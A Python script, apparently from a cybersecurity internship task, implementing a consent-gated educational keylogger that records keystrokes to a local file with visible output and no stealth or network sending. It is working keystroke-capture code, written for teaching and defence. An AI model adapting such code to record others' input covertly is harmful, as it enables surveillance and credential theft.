#!/usr/bin/env python3
"""
Educational Keylogger  -  Arch Technologies Cyber Security Internship (Task 2)
=============================================================================
A SAFE, CONSENT-BASED demonstration of how software keystroke logging works,
built to understand the threat and how to defend against it.

This program is deliberately NOT stealthy:
  * It shows a clear banner and asks for consent before it starts.
  * It runs in a visible console window and prints a live keystroke count.
  * It writes ONLY to a local file (keylog.txt) in this folder.
  * It does NOT hide itself, auto-start, or send data anywhere over a network.

Run it only on your own computer, on your own keyboard, to study the concept.
Using a keylogger to capture another person's input without their knowledge
is illegal in most countries. This script is for learning and defence.

Author : Ali Abbas Qazi
Usage  : pip install pynput
         python3 keylogger.py
Stop   : press ESC, or Ctrl+C in the console.
"""

import datetime
import sys

try:
    from pynput import keyboard
except ImportError:
    print("[!] This demo needs the 'pynput' library.  Install it with:")
    print("    pip install pynput")
    sys.exit(1)

LOG_FILE = "keylog.txt"

BANNER = r"""
============================================================
        EDUCATIONAL KEYLOGGER  -  DEMONSTRATION ONLY
============================================================
 This tool records keystrokes from THIS computer to a local
 file ({log}) so you can see how a software keylogger works.

 * It is running in plain sight, on purpose.
 * It logs only to a local file. Nothing is sent anywhere.
 * Press ESC at any time to stop and save the log.

 Recording another person's keystrokes without consent is
 illegal. Use this only on your own machine, to learn.
============================================================
""".format(log=LOG_FILE)

# How many keystrokes have been captured this session.
count = 0


def timestamp():
    return datetime.datetime.now().strftime("%Y-%m-%d %H:%M:%S")


def write(text):
    """Append text to the local log file."""
    with open(LOG_FILE, "a", encoding="utf-8") as f:
        f.write(text)


def format_key(key):
    """Turn a pynput key object into readable text for the log."""
    special = {
        keyboard.Key.space: " ",
        keyboard.Key.enter: "\n",
        keyboard.Key.tab: "\t",
    }
    if key in special:
        return special[key]
    # printable character keys
    try:
        return key.char
    except AttributeError:
        # other special keys -> show the name in brackets, e.g. [BACKSPACE]
        return "[" + key.name.upper() + "]"


def on_press(key):
    global count
    if key == keyboard.Key.esc:
        print("\n[*] ESC pressed - stopping.")
        return False  # stops the listener

    write(format_key(key))
    count += 1
    # live, visible feedback so the tool is never hidden
    print(f"\r[*] Keystrokes captured this session: {count}", end="", flush=True)


def main():
    print(BANNER)
    consent = input("Type  YES  to confirm this is your own machine and start: ").strip()
    if consent != "YES":
        print("[*] Consent not given. Exiting without recording.")
        return

    header = (f"\n===== Session started {timestamp()} "
              f"(educational demo, user consented) =====\n")
    write(header)
    print(f"\n[*] Recording to '{LOG_FILE}'. Press ESC to stop.\n")

    with keyboard.Listener(on_press=on_press) as listener:
        listener.join()

    footer = f"\n===== Session ended {timestamp()} - {count} keystrokes =====\n"
    write(footer)
    print(f"[*] Saved {count} keystrokes to '{LOG_FILE}'.")
    print("[*] Open that file to see what a keylogger would capture.")


if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        print("\n[*] Interrupted. Log saved.")
